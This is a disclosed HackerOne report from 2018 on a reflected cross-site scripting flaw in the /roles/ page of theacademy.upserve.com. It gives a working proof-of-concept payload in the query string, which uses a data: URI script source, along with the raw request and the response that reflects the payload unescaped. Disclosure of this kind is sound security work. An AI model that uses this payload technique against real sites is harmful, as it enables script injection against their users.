---
title: "[theacademy.upserve.com] Reflected XSS Query-String"
type: raw-vuln-report
source: hackerone
program: upserve
platform_id: "389592"
url: https://hackerone.com/reports/389592
severity: low
state: closed
published: 2018-10-19
submitted: 2018-08-02
fetched_at: 2026-11-04
immutable: true
---

# [theacademy.upserve.com] Reflected XSS Query-String

## Report Details
- **Report ID**: 389592
- **URL**: https://hackerone.com/reports/389592
- **State**: Closed
- **Severity**: low
- **Submitted**: 2018-08-02T11:35:23.605Z
- **Disclosed**: 2018-10-19T13:24:44.659Z

## Reporter
- **Username**: bobrov
- **Name**: N/A

## Team
- **Name**: N/A
- **Handle**: upserve

## Vulnerability Information
**Steps To Reproduce:**
Open URL in FireFox:
```
https://theacademy.upserve.com/roles/?%22%3E%3Cscript//src=data&colon;,alert(location)//
```

**HTTP Request**
```http
GET /roles/?%22%3E%3Cscript//src=data&colon;,alert(location)// HTTP/1.1
Host: theacademy.upserve.com
```

**HTTP Response**
```html
<a class="category dropdown-item name-sort sorting-desc" href="/roles/?"><script//src=data&colon;,alert(location)//&orderby=name&order=DESC">Name</a>
<a class="category dropdown-item views-sort " href="/roles/?"><script//src=data&colon;,alert(location)//&orderby=views&order=DESC" >Views</a>
<a class="category dropdown-item duration-sort " href="/roles/?"><script//src=data&colon;,alert(location)//&orderby=duration&order=DESC">Duration</a>
```

## Impact

Reflected XSS

## Attachments
No attachments
